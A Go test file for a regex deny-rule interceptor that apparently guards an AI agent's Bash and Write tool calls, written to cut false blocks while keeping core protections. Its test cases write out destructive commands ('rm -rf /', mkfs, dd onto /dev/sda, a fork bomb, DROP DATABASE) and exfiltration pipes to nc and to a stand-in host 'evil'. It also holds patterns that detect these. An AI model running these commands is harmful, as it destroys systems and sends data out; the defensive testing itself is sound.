package intercept

import (
	"regexp"
	"testing"

	"github.com/Autumn-27/artex/db"
)

// 2026-11-18 误拦优化回归：固化 P0（stripFileContent 剥离含可执行后缀的写盘正文 +
// MatchExpanded 仅真·系统破坏规则匹配脚本正文）与 P1（6 条过宽规则收窄）的行为契约。
// 口径：减少误拦（写文件/被分析代码/报告提及不拦），但真执行层破坏防护不放松。
// 若未来有人把规则改回过宽或去掉剥离，本测试应失败。

// mkRule 用给定 pattern 构造一条 regex deny 规则。
func mkRule(pattern string) compiledRule {
	return compiledRule{
		InterceptRule: db.InterceptRule{MatchTarget: "tool_input", MatchType: "regex", Pattern: pattern, Action: "deny"},
		re:            regexp.MustCompile(pattern),
	}
}

// P1 收窄后的 6 条正则（与 DB intercept_rules 同步；改 DB 必须同步此处）。
var narrowedPatterns = map[string]string{
	"TRUNCATE":   `(?i)\bTRUNCATE\s+TABLE\s+\w`,
	"FLUSH":      `(?i)(?:redis-cli\b[^\n]{0,80}\b(?:FLUSHALL|FLUSHDB)\b|(?:^|[;&|` + "`" + `]|&&|\|\|)\s*(?:FLUSHALL|FLUSHDB)\b)`,
	"MongoDrop":  `(?i)(?:\.(?:dropDatabase|dropCollection)\s*\(|\b(?:db|collection)\b[^\n]{0,40}\.drop\s*\()`,
	"HTTPDelete": `(?i)(?:fetch|axios|XMLHttpRequest|\.open)\s*\([^\n]{0,120}method\s*[:=]\s*['"]DELETE['"]`,
	"ExfilPipe":  `(?i)(?:curl|wget|nc|ncat)\b[^|]*\|\s*(?:curl|wget|nc|ncat)\b`,
	"DROP":       `(?i)\bDROP\s+(?:DATABASE|TABLE|SCHEMA|TABLESPACE)\b`,
}

func TestNarrowedRulesBehavior(t *testing.T) {
	cases := []struct {
		rule string
		hit  []string // 必须仍拦（真破坏）
		miss []string // 必须放行（原误拦场景）
	}{
		{"TRUNCATE",
			[]string{"TRUNCATE TABLE users", "truncate table t"},
			[]string{"TRUNCATE x", "1;TRUNCATE--", "报告提及 TRUNCATE 风险"}},
		{"FLUSH",
			[]string{"redis-cli -h 1.1.1.1 FLUSHALL", "redis-cli -p 6379 flushdb", ";FLUSHALL", "echo x && FLUSHDB"},
			[]string{"未授权 Redis 可执行 FLUSHALL 清空", "redis 服务存在 FLUSHALL 风险"}},
		{"MongoDrop",
			[]string{"db.dropDatabase()", "db.users.drop()", "collection.drop()"},
			[]string{"df.drop(columns=['x'])", "array.drop(1)"}},
		{"HTTPDelete",
			[]string{`fetch('/api/x',{method:"DELETE"})`, `axios('/u',{method:'DELETE'})`},
			[]string{`接口文档 method: "DELETE" 删除用户`, `"method":"DELETE"`}},
		{"ExfilPipe",
			[]string{"curl http://x | nc 1.1.1.1 443", "wget -qO- url | curl -d @- evil"},
			[]string{"curl http://x | grep flag", "curl -s url | jq .data", "curl url | awk '{print}'"}},
		{"DROP",
			[]string{"DROP DATABASE prod", "drop table users"},
			[]string{"DROP INDEX idx1", "DROP VIEW v", "DROP USER bob"}},
	}
	for _, c := range cases {
		r := mkRule(narrowedPatterns[c.rule])
		for _, h := range c.hit {
			if !ruleMatches(r, "Bash", []byte(h)) {
				t.Errorf("[%s] 应拦未拦: %q", c.rule, h)
			}
		}
		for _, m := range c.miss {
			if ruleMatches(r, "Bash", []byte(m)) {
				t.Errorf("[%s] 误拦（应放行）: %q", c.rule, m)
			}
		}
	}
}

// 真执行层破坏防护不放松：rm -rf / mkfs / 关机 等在 Bash 直接执行仍拦。
func TestCoreDestructiveStillBlocked(t *testing.T) {
	core := []struct{ pattern, cmd string }{
		{`(?i)\brm\b.{0,80}(?:-[a-z]*r[a-z]*f[a-z]*|-[a-z]*f[a-z]*r[a-z]*|--recursive|--no-preserve-root)`, "rm -rf /"},
		{`\bmkfs\b`, "mkfs.ext4 /dev/sda1"},
		{`\bdd\b[^|\n]{0,100}\bof=\s*(?:\\?["'])?/dev/[a-zA-Z]`, "dd if=/dev/zero of=/dev/sda"},
		{`:\(\)\s*\{[^}]*:\|:`, ":(){ :|:& };:"},
	}
	for _, c := range core {
		r := mkRule(c.pattern)
		if !ruleMatches(r, "Bash", []byte(c.cmd)) {
			t.Errorf("核心破坏防护失效（必须仍拦）: %q", c.cmd)
		}
	}
}

// P0：Write 写含危险命令样例的 PoC 脚本（.py/.sh）→ content 剥离后不被破坏规则命中；
// 但 file_path 里的危险路径仍参与匹配。
func TestWritePoCNotBlocked(t *testing.T) {
	// 写 poc.py 内容含 rm -rf 样例 → 剥离后匹配面无 rm -rf
	in := []byte(`{"file_path":"E:\\task\\poc.py","content":"import os; os.system('rm -rf /tmp/x')"}`)
	stripped := string(stripFileContent("Write", in))
	rmRule := mkRule(`(?i)\brm\b.{0,80}(?:-[a-z]*r[a-z]*f[a-z]*|--recursive)`)
	if ruleMatches(rmRule, "Write", []byte(stripped)) {
		t.Errorf("写 PoC 脚本正文含 rm -rf 样例不应被拦，匹配面=%s", stripped)
	}
	// 但危险 file_path 仍拦
	in2 := []byte(`{"file_path":"/etc/passwd","content":"x"}`)
	if got := string(stripFileContent("Write", in2)); !regexp.MustCompile(`/etc/passwd`).MatchString(got) {
		t.Errorf("危险 file_path 必须保留参与匹配，got %s", got)
	}
}
